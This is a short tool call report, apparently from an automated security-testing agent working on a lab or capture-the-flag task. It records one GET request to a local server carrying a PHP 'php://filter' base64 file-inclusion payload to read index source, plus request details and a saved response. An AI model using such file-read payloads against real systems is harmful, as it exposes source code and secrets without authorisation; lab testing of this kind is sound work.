# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: try_read_index_source
- **Call ID**: 3JLRkOeP8UXEzmgBkKc4KlrBYKs

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: PD9waHA
method: GET
query-params: page=php://filter/convert.base64-encode/resource=index
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32867/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32867/)
[info] request packet (237 bytes):
GET /?page=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex HTTP/1.1
Host: 127.0.0.1:32867
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32867 is open
[info] dns: 209ns, connect: 236.585µs, server: 2.234417ms, total: 3.124725ms
[info] response: HTTP/1.1 200 OK (body size: 9172)
[info] request packet [size:237] saved to /home/djx/yakit-projects/temp/http-request-1578133806.txt
[info] response packet [size:9352] saved to /home/djx/yakit-projects/temp/http-response-2486139707.txt
[info] response packet too large (9352 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: PD9waHA
``````````

## STDERR

(empty)
